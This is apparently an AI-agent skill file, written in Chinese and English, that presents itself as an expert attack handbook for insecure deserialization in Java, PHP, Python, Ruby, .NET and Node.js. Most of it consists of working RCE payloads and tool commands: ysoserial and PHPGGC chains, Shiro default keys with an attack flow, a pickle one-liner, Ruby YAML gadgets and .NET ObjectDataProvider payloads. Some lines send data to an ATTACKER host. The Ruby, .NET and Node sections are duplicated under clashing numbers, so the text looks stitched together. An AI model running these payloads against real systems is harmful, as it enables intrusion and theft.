---
name: deserialization-insecure
description: >-
  不安全反序列化手册。当 Java、PHP 或 Python 应用通过 ObjectInputStream、unserialize、pickle 或类似机制反序列化不可信数据，可能导致 RCE、文件访问或权限提升时使用。
---

# 技能：不安全反序列化 — 专家攻击手册

> **AI 加载说明**：跨 Java、PHP 和 Python 的专家级反序列化技术。涵盖 gadget 链选择、流量指纹识别、工具使用（ysoserial、PHPGGC）、Shiro/WebLogic/Commons Collections 细节、Phar 反序列化以及 Python pickle 滥用。基础模型常忽略“找到 sink”与“找到可用 gadget 链”之间的区别。

## 0. 相关路由

- [jndi-injection](../jndi-injection/SKILL.md) 当反序列化导致 JNDI 查找时（例如 JDK 8u191 之后通过 LDAP → 反序列化绕过）
- [unauthorized-access-common-services](../unauthorized-access-common-services/SKILL.md) 当反序列化端点是暴露的管理服务（RMI Registry、T3、AJP）时
- [ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md) 当 WAF 拦截你的 BCEL ClassLoader 或 Fastjson `@type` payload 时——Ghost Bits 将每个字节码字节包裹在一个低 8 位与之匹配的 Unicode 字符中，从而产生 WAF 无法指纹识别的 payload

### 进阶参考

在以下情况下也请加载 [JAVA_GADGET_CHAINS.md](./JAVA_GADGET_CHAINS.md)：
- Java gadget 链版本兼容性矩阵（CommonsCollections 1–7、CommonsBeanutils、Spring、纯 JDK、Groovy、Hibernate、ROME、C3P0 等）
- SnakeYAML gadget（ScriptEngineManager/URLClassLoader）及利用 JAR 结构
- Hessian/Kryo/Avro/XStream 反序列化模式与流量指纹
- .NET ViewState 反序列化（machineKey 要求、使用 ysoserial.net 伪造 ViewState、Blacklist3r）
- Ruby YAML.load 与 YAML.safe_load 的利用对比及特定版本链
- 检测指纹：按格式划分的魔数表（Java `AC ED`、.NET `AAEAAD`、Python pickle `80 0N`、PHP `O:`、Ruby `04 08`）

---

## 1. 流量指纹识别 — 是否为反序列化？

### Java 序列化对象

| 指示特征 | 查找位置 |
|---|---|
| 十六进制 `ac ed 00 05` | 请求/响应体、cookie、POST 参数中的原始二进制 |
| Base64 `rO0AB` | Cookie（`rememberMe`）、隐藏表单字段、JWT claims |
| `Content-Type: application/x-java-serialized-object` | HTTP 头 |
| T3/IIOP 协议流量 | WebLogic 端口（7001、7002） |

### PHP 序列化对象

| 指示特征 | 查找位置 |
|---|---|
| `O:NUMBER:"ClassName"` 模式 | POST 体、cookie、session 文件 |
| `a:NUMBER:{`（数组） | 相同位置 |
| `phar://` URI 使用 | 接受用户可控路径的文件操作 |

### Python Pickle

| 指示特征 | 查找位置 |
|---|---|
| 十六进制 `80 03` 或 `80 04`（protocol 3/4） | 请求、消息队列中的二进制数据 |
| Base64 编码的二进制块 | API 参数、cookie、Redis 值 |
| 源码中的 `pickle.loads` / `pickle.load` | 代码审计 / 白盒测试 |

---

## 2. Java — GADGET 链与工具

### ysoserial — 主要工具

```bash
# Generate payload (example: CommonsCollections1 chain with command)
java -jar ysoserial.jar CommonsCollections1 "curl http://ATTACKER/pwned" > payload.bin

# Base64-encode for HTTP transport
java -jar ysoserial.jar CommonsCollections1 "id" | base64 -w0

# Common chains to try (ordered by frequency of vulnerable dependency):
# CommonsCollections1-7  — Apache Commons Collections 3.x / 4.x
# Spring1, Spring2       — Spring Framework
# Groovy1               — Groovy
# Hibernate1            — Hibernate
# JBossInterceptors1    — JBoss
# Jdk7u21               — JDK 7u21 (no extra dependency)
# URLDNS                — DNS-only confirmation (no RCE, works everywhere)
```

### URLDNS — 安全确认探针

URLDNS 会触发 DNS 查询而不执行 RCE——可安全确认反序列化且不造成损害：

```bash
java -jar ysoserial.jar URLDNS "http://UNIQUE_TOKEN.burpcollaborator.net" > probe.bin
```

协作器收到 DNS 命中 = 反序列化已确认。随后升级到 RCE 链。

### Commons Collections — 经典链

当 classpath 中存在 `org.apache.commons.collections`（3.x）且应用对不可信数据调用 `readObject()` 时，该漏洞存在。

链中的关键类：`InvokerTransformer` → `ChainedTransformer` → `TransformedMap` → 在反序列化期间触发 `Runtime.exec()`。

### Apache Shiro — rememberMe 反序列化

Shiro 使用 AES-CBC 加密 `rememberMe` cookie 中的序列化 Java 对象。

```text
Known hard-coded keys (SHIRO-550 / CVE-2016-4437):
kPH+bIxk5D2deZiIxcaaaA==          # most common default
wGJlpLanyXlVB1LUUWolBg==          # another common default in older versions
4AvVhmFLUs0KTA3Kprsdag==
Z3VucwAAAAAAAAAAAAAAAA==
```

**攻击流程**：
1. 检测：无效 session 时响应会设置 `rememberMe=deleteMe` cookie
2. 生成 ysoserial payload（推荐 CommonsCollections6，兼容性广）
3. 使用已知 key + 随机 IV 进行 AES-CBC 加密
4. Base64 编码 → 设置为 `rememberMe` cookie 值
5. 发送请求 → 服务器解密 → 反序列化 → RCE

**DNSLog 确认**（在完整 RCE 之前）：使用 URLDNS 链 → `java -jar ysoserial.jar URLDNS "http://xxx.dnslog.cn"` → 加密 → 设置 cookie → 检查 DNSLog 是否收到命中。

**修复后（随机 key）**：Key 仍可能通过 padding oracle 或其他 CVE（SHIRO-721）泄露。

### WebLogic 反序列化

多种向量：
- **T3 协议**（端口 7001）：直接注入序列化对象
- **XMLDecoder**（CVE-2017-10271）：通过 `/wls-wsat/CoordinatorPortType` 进行基于 XML 的反序列化
- **IIOP 协议**：T3 的替代方案

```bash
# T3 probe — check if T3 is exposed:
nmap -sV -p 7001 TARGET
# Look for: "T3" or "WebLogic" in service banner
```

### Java RMI Registry

RMI Registry（端口 1099）在设计上就接受序列化对象：

```bash
# ysoserial exploit module for RMI:
java -cp ysoserial.jar ysoserial.exploit.RMIRegistryExploit TARGET 1099 CommonsCollections1 "id"

# Requires: vulnerable library on target's classpath
# Works on: JDK <= 8u111 without JEP 290 deserialization filter
```

### JDK 版本约束

| JDK 版本 | 影响 |
|---|---|
| < 8u121 | RMI/LDAP 远程类加载可用 |
| 8u121-8u190 | RMI 为 `trustURLCodebase=false`；LDAP 仍然可用 |
| >= 8u191 | RMI 与 LDAP 远程类加载均被阻止 |
| >= 8u191 绕过 | 使用 LDAP → 返回序列化 gadget 对象（而非远程类） |

---

## 3. PHP — unserialize 与 PHAR

### 魔术方法链

PHP 反序列化按顺序触发魔术方法：

```
__wakeup()  → called immediately on unserialize()
__destruct() → called when object is garbage-collected
__toString() → called when object is used as string
__call()     → called for inaccessible methods
```

**攻击**：构造一个序列化对象，使其 `__destruct()` 或 `__wakeup()` 触发危险操作（文件写入、SQL 查询、命令执行、SSRF）。

### 序列化对象格式

```php
O:8:"ClassName":2:{s:4:"prop";s:5:"value";s:4:"cmd";s:2:"id";}
// O:LENGTH:"CLASS":PROP_COUNT:{PROPERTIES}
```

### phpMyAdmin 配置注入（真实案例）

phpMyAdmin 的 `PMA_Config` 类通过 `source` 属性读取任意文件：

```text
action=test&configuration=O:10:"PMA_Config":1:{s:6:"source";s:11:"/etc/passwd";}
```

### PHPGGC — PHP Gadget 链生成器

```bash
# List available chains:
phpggc -l

# Generate payload (example: Laravel RCE):
phpggc Laravel/RCE1 system id

# Common chains:
# Laravel/RCE1-10
# Symfony/RCE1-4
# Guzzle/RCE1
# Monolog/RCE1-2
# WordPress/RCE1
# Slim/RCE1
```

### Phar 反序列化

Phar 归档包含序列化元数据。对 `phar://` URI 的任何文件操作都会触发反序列化——即使从未直接调用 `unserialize()`。

**触发函数**（部分列表）：
```
file_exists()    file_get_contents()    fopen()
is_file()        is_dir()               copy()
filesize()       filetype()             stat()
include()        require()              getimagesize()
```

**攻击流程**：
1. 上传有效文件（例如包含 phar 多态文件的 JPEG）
2. 触发文件操作：`file_exists("phar://uploads/avatar.jpg")`
3. PHP 反序列化 phar 元数据 → gadget 链执行

```bash
# Generate phar with PHPGGC:
phpggc -p phar -o exploit.phar Monolog/RCE1 system id
```

---

## 4. PYTHON — PICKLE

### __reduce__ 方法

Python 的 `pickle.loads()` 在反序列化期间会对对象调用 `__reduce__()`，该方法可以返回一个可调用对象加参数：

```python
import pickle
import os

class Exploit:
    def __reduce__(self):
        return (os.system, ("id",))

payload = pickle.dumps(Exploit())
# Send payload to target that calls pickle.loads()
```

### 分析 Pickle 操作码

```python
import pickletools
pickletools.dis(payload)
# Shows opcodes: GLOBAL, REDUCE, etc.
# Look for GLOBAL referencing dangerous modules (os, subprocess, builtins)
```

### 常见 Python 反序列化 Sink

```python
pickle.loads(user_data)
pickle.load(file_handle)
yaml.load(data)           # PyYAML without Loader=SafeLoader
jsonpickle.decode(data)
shelve.open(path)
```

### 防御绕过：RestrictedUnpickler

即使使用了 `RestrictedUnpickler.find_class`，也要检查白名单是否过于宽泛：

```python
class RestrictedUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if module == "builtins" and name in safe_builtins:
            return getattr(builtins, name)
        raise pickle.UnpicklingError(f"forbidden: {module}.{name}")
```

如果 `safe_builtins` 包含 `eval`、`exec` 或 `__import__` → 仍然可利用。

---

## 5. 检测方法论

```
Found binary blob or encoded object in request/cookie?
├── Java signature (ac ed / rO0AB)?
│   ├── Use URLDNS probe for safe confirmation
│   ├── Identify libraries (error messages, known product)
│   └── Try ysoserial chains matching identified libraries
│
├── PHP signature (O:N:"...)?
│   ├── Identify framework (Laravel, Symfony, WordPress)
│   ├── Try PHPGGC chains for that framework
│   └── Check for phar:// wrapper in file operations
│
├── Python (opaque binary, base64 blob)?
│   ├── Try pickle payload with DNS callback
│   └── Check if PyYAML unsafe load is used
│
└── Not sure?
    ├── Try URLDNS payload (Java) — check DNS
    ├── Try PHP serialized test string
    └── Monitor error messages for class loading failures
```

---

## 6. 防御意识

| 语言 | 缓解措施 |
|---|---|
| Java | JEP 290 反序列化过滤器；白名单限定允许的类；避免对不可信数据使用 `ObjectInputStream`；改用 JSON/Protobuf |
| PHP | 避免对用户输入使用 `unserialize()`；改用 `json_decode()`；在文件操作中阻止 `phar://` |
| Python | `pickle` 仅用于可信数据；外部输入使用 `json`；PyYAML：始终使用 `yaml.safe_load()` |

---

## 7. 快速参考 — 关键 PAYLOAD

```text
# Java — URLDNS confirmation
java -jar ysoserial.jar URLDNS "http://TOKEN.collab.net"

# Java — RCE via CommonsCollections
java -jar ysoserial.jar CommonsCollections1 "curl http://ATTACKER/pwned"

# PHP — Laravel RCE
phpggc Laravel/RCE1 system "id"

# PHP — Phar polyglot
phpggc -p phar -o exploit.phar Monolog/RCE1 system "id"

# Python — Pickle RCE
python3 -c "import pickle,os;print(pickle.dumps(type('X',(),{'__reduce__':lambda s:(os.system,('id',))})()).hex())"

# Shiro default key test
rememberMe=<AES-CBC(key=kPH+bIxk5D2deZiIxcaaaA==, payload=ysoserial_output)>
```

---

## 8. Ruby 反序列化

### Ruby Marshal

- 对不可信数据调用 `Marshal.load` → RCE
- 指纹：二进制数据，无常见文本头
- 存在适用于多种 Ruby 版本的 gadget 链
- Docker 验证：通过 `[hex_string].pack("H*")` 使用十六进制 payload

### Ruby YAML (YAML.load)

- `YAML.load`（不是 `YAML.safe_load`）会执行任意 Ruby 对象
- **Ruby 2.7.2 之前**：`Gem::Requirement` 链 → `git_set: id` / `git_set: sleep 600`
- **Ruby 2.x-3.x**：`Gem::Installer` → `TarReader` → `Kernel#system` 链（更长，多步骤）
- 始终测试：`YAML.load("--- !ruby/object:Gem::Installer\ni: x")` 以检查类实例化
- Payload 模板：

```yaml
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::DependencyList
  type: :runtime
  specs:
    - !ruby/object:Gem::StubSpecification
      loaded_from: "|id"
```

- 注意：`YAML.safe_load` 是安全的（Ruby 2.1+）；`Psych.safe_load` 也安全

---

## 9. .NET 反序列化

- **流量指纹**：
  - BinaryFormatter：十六进制 `AAEAAD`（base64 `AAEAAAD/////`）
  - ViewState：十六进制 `FF01` 或 `/w` 前缀
  - JSON.NET：JSON 中的 `$type` 属性
- **BinaryFormatter**（最危险，在 .NET 5+ 中已弃用）：任意类型实例化
- **XmlSerializer**：用于命令执行的 `ObjectDataProvider` + `XamlReader` 链

  ```xml
  <root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:od="http://schemas.microsoft.com/powershell/2004/04" type="System.Windows.Data.ObjectDataProvider">
    <od:MethodName>Start</od:MethodName>
    <od:MethodParameters><sys:String>cmd</sys:String><sys:String>/c calc</sys:String></od:MethodParameters>
    <od:ObjectInstance xsi:type="System.Diagnostics.Process"/>
  </root>
  ```

- **NetDataContractSerializer**：与 BinaryFormatter 类似，XML 中包含完整类型信息
- **LosFormatter**：用于 ViewState，反序列化为 `ObjectStateFormatter`
- **JSON.NET**：`$type` 属性启用类型控制 → `ObjectDataProvider` + `ExpandedWrapper` 链

  ```json
  {"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","MethodParameters":{"$type":"System.Collections.ArrayList","$values":["cmd","/c calc"]},"ObjectInstance":{"$type":"System.Diagnostics.Process, System"}}
  ```

- **工具**：`ysoserial.net` — 为所有 .NET 格式化器生成 payload

  ```text
  ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "calc" -o base64
  ysoserial.exe -f Json.Net -g ObjectDataProvider -c "calc"
  ```

- **POP gadget**：`ObjectDataProvider`、`ExpandedWrapper`、`AssemblyInstaller.set_Path`

---

## 10. Node.js 反序列化

- **node-serialize**：结合 IIFE（立即调用函数表达式）的 `unserialize()`
  - Payload 标记：`_$$ND_FUNC$$_`
  - 在末尾添加 `()` 以自动执行：

  ```json
  {"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('COMMAND')}()"}
  ```

- **funcster**：`__js_function` 属性 → 通过 `constructor.constructor` 访问 `process`

  ```json
  {"__js_function":"function(){return global.process.mainModule.require('child_process').execSync('id').toString()}"}
  ```

- **cryo**：与 funcster 类似，序列化 JS 对象并支持函数

---

## RUBY 反序列化

### Marshal（二进制格式）
```ruby
# Ruby's Marshal.load is equivalent to Java's ObjectInputStream
# Any class with marshal_dump/marshal_load can be a gadget

# Detection: binary data starting with \x04\x08
# Or hex: 0408

# PoC gadget (requires vulnerable class in scope):
payload = "\x04\x08..." # hex-encoded gadget chain
Marshal.load(payload)    # triggers arbitrary code execution
```

### YAML.load（严重 — 最常见的 Ruby 反序列化 sink）
```ruby
# YAML.load (NOT YAML.safe_load) deserializes arbitrary Ruby objects

# Ruby <= 2.7.2 — Gem::Requirement chain:
# Triggers via !ruby/object constructor
---
!ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::DependencyList
  specs:
    - !ruby/object:Gem::Source
      current_fetch_uri: !ruby/object:URI::Generic
        path: "| id"

# Ruby 2.x–3.x — Gem::Installer chain:
# Uses Gem::Installer → Gem::StubSpecification → Kernel#system
---
!ruby/hash:Gem::Installer
i: x
!ruby/hash:Gem::SpecFetcher
i: y
!ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::Package::TarReader
  io: &1 !ruby/object:Net::BufferedIO
    io: &1 !ruby/object:Gem::Package::TarReader::Entry
      read: 0
      header: "abc"
    debug_output: &1 !ruby/object:Net::WriteAdapter
      socket: &1 !ruby/object:Gem::RequestSet
        sets: !ruby/object:Net::WriteAdapter
          socket: !ruby/module 'Kernel'
          method_id: :system
        git_set: id    # <-- command to execute
      method_id: :resolve

# Safe alternative: YAML.safe_load (whitelist of allowed types)
```

### 工具
- `elttam/ruby-deserialization` — Ruby gadget 链生成器
- 受 `frohoff/ysoserial` 启发 → 查看 Ruby 专用分支

---

## .NET 反序列化

### 流量指纹识别

| 指示特征 | 序列化器 |
|---|---|
| 十六进制 `00 01 00 00 00` / Base64 `AAEAAD` | BinaryFormatter |
| 十六进制 `FF 01` / Base64 `/w` | DataContractSerializer |
| ViewState 以 `__VIEWSTATE` 开头 | LosFormatter / ObjectStateFormatter |
| 带 `$type` 属性的 JSON | JSON.NET（Newtonsoft）TypeNameHandling |
| 含 `<ObjectDataProvider>` 的 XML | XmlSerializer / NetDataContractSerializer |

### BinaryFormatter / LosFormatter
```
# Most dangerous — arbitrary type instantiation
# Tool: ysoserial.net

ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "calc.exe" -o base64
ysoserial.exe -g TextFormattingRunProperties -f BinaryFormatter -c "cmd /c whoami > C:\\out.txt" -o base64

# LosFormatter wraps BinaryFormatter — same gadgets work
ysoserial.exe -g TypeConfuseDelegate -f LosFormatter -c "calc.exe" -o base64
```

### XmlSerializer + ObjectDataProvider
```xml
<root>
  <ObjectDataProvider MethodName="Start" xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation">
    <ObjectDataProvider.MethodParameters>
      <sys:String xmlns:sys="clr-namespace:System;assembly=mscorlib">cmd.exe</sys:String>
      <sys:String xmlns:sys="clr-namespace:System;assembly=mscorlib">/c whoami</sys:String>
    </ObjectDataProvider.MethodParameters>
    <ObjectDataProvider.ObjectInstance>
      <ProcessStartInfo xmlns="clr-namespace:System.Diagnostics;assembly=System">
        <ProcessStartInfo.FileName>cmd.exe</ProcessStartInfo.FileName>
        <ProcessStartInfo.Arguments>/c whoami</ProcessStartInfo.Arguments>
      </ProcessStartInfo>
    </ObjectDataProvider.ObjectInstance>
  </ObjectDataProvider>
</root>
```

### JSON.NET with TypeNameHandling
```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "MethodParameters": {
    "$type": "System.Collections.ArrayList, mscorlib",
    "$values": ["cmd.exe", "/c whoami"]
  },
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System"
  }
}
```
当 `TypeNameHandling` 设置为 `Auto`、`Objects`、`Arrays` 或 `All` 时存在漏洞。

### 工具
- `pwntester/ysoserial.net` — 主要的 .NET 反序列化 payload 生成器
- Gadget 链：TypeConfuseDelegate、TextFormattingRunProperties、PSObject、ActivitySurrogateSelectorFromFile

---

## NODE.JS 反序列化

### node-serialize（IIFE 模式）
```javascript
// node-serialize uses eval() internally
// Payload uses _$$ND_FUNC$$_ marker + IIFE:

var payload = '{"rce":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\'id\',function(error,stdout,stderr){console.log(stdout)});}()"}';

// The trailing () makes it an Immediately Invoked Function Expression
// When unserialize() processes this, it executes the function

// Full HTTP exploit (in cookie or body):
{"username":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://ATTACKER/?x=$(id|base64)',function(e,o,s){});}()","email":"test@test.com"}
```

### funcster
```javascript
// funcster deserializes functions via constructor.constructor pattern:
{"__js_function":"function(){var net=this.constructor.constructor('return require')()('child_process');return net.execSync('id').toString();}"}
```

### PHP create_function + 反序列化组合
```php
// When a PHP class uses create_function in __destruct or __wakeup:
// Serialize an object where:
$a = "create_function";
$b = ";}system('id');/*";
// The lambda body becomes: function(){ ;}system('id');/* }
// Closing the original function body and injecting a command

// In serialized form, private properties need \0ClassName\0 prefix:
O:7:"Noteasy":2:{s:19:"\0Noteasy\0method_name";s:15:"create_function";s:14:"\0Noteasy\0args";s:21:";}system('id');/*";}
```

---

## 11. RUBY 反序列化

### Marshal
```ruby
# Ruby's native serialization. Dangerous when deserializing untrusted data.
# Detection: Binary data starting with \x04\x08

# One-liner gadget verification (hex-encoded payload):
payload = ["040802"].pack("H*")  # Minimal Marshal header
Marshal.load(payload)
```

### YAML（CVE 丰富的攻击面）
```ruby
# YAML.load is DANGEROUS — equivalent to eval for Ruby objects
# Safe alternative: YAML.safe_load

# Ruby <= 2.7.2: Gem::Requirement chain
--- !ruby/object:Gem::Requirement
requirements:
  - !ruby/object:Gem::DependencyList
    specs:
    - !ruby/object:Gem::Source
      uri: "| id"

# Ruby 2.x-3.x: Gem::Installer chain (more complex)
# Triggers: git_set → Kernel#system
--- !ruby/object:Gem::Installer
i: x
# (Full chain available in ysoserial-ruby / blind-ruby-deserialization)

# Universal detection: supply YAML that triggers DNS callback
--- !ruby/object:Gem::Fetcher
uri: http://BURP_COLLAB/
```

**工具**：`elttam/ruby-deserialization`、`mbechler/ysoserial`（Ruby 版本）

---

## 12. .NET 反序列化

### 指纹识别
| 魔数 | 格式 |
|---|---|
| `AAEAAD`（base64）/ `00 01 00 00 00`（十六进制） | BinaryFormatter |
| `FF 01` 或 `/w`（base64） | ViewState（ObjectStateFormatter） |
| `<`（XML 开头） | XmlSerializer / DataContractSerializer |
| 带 `$type` 键的 JSON | JSON.NET（启用 TypeNameHandling） |

### BinaryFormatter（最危险）
```
# Always dangerous when deserializing untrusted data
# Tool: ysoserial.net
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "whoami" -o base64
ysoserial.exe -f BinaryFormatter -g WindowsIdentity -c "calc" -o raw
```

### ViewState (ASP.NET)
```
# If __VIEWSTATE is not MAC-protected (enableViewStateMac=false):
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami" --validationalg="SHA1" --validationkey="KNOWN_KEY"

# Leak machineKey from web.config (via LFI/backup) → forge ViewState
```

### XmlSerializer + ObjectDataProvider
```xml
<root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" 
      xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <ObjectDataProvider MethodName="Start">
    <ObjectInstance xsi:type="Process">
      <StartInfo>
        <FileName>cmd.exe</FileName>
        <Arguments>/c whoami</Arguments>
      </StartInfo>
    </ObjectInstance>
  </ObjectDataProvider>
</root>
```

### JSON.NET（$type 滥用）
```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System",
    "StartInfo": {
      "$type": "System.Diagnostics.ProcessStartInfo, System",
      "FileName": "cmd.exe",
      "Arguments": "/c whoami"
    }
  }
}
```
当 JSON 反序列化设置中 `TypeNameHandling != None` 时存在漏洞。

### 工具
- `pwntester/ysoserial.net` — 主要的 .NET gadget 链生成器
- `NotSoSecure/Blacklist3r` — 使用已知 machineKey 解密/伪造 ViewState

---

## 13. Node.js 反序列化

### node-serialize（IIFE 注入）
```javascript
// Vulnerable pattern:
var serialize = require('node-serialize');
var obj = serialize.unserialize(userInput);

// Payload: IIFE (Immediately Invoked Function Expression)
// The _$$ND_FUNC$$_ prefix signals a serialized function
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id',function(error,stdout,stderr){console.log(stdout)})}()"}

// Key: the () at the end causes immediate execution upon deserialization
```

### funcster
```javascript
// Vulnerable: funcster.deepDeserialize(userInput)
// Payload uses __js_function to inject via constructor chain:
{"__js_function":"function(){var net=this.constructor.constructor('return this')().process.mainModule.require('child_process');return net.execSync('id').toString()}()"}
```

### PHP create_function + 反序列化组合
```php
// When create_function is available and object is deserialized:
// Payload creates lambda with injected code:
$a = "create_function";
$b = ";}system('id');/*";
// The lambda body becomes: function anonymous() { ;}system('id');/* }
// Effective: close original body, inject command, comment out rest

// In serialized form (with private property \0ClassName\0):
O:8:"ClassName":2:{s:13:"\0ClassName\0func";s:15:"create_function";s:12:"\0ClassName\0arg";s:18:";}system('id');/*";}
```
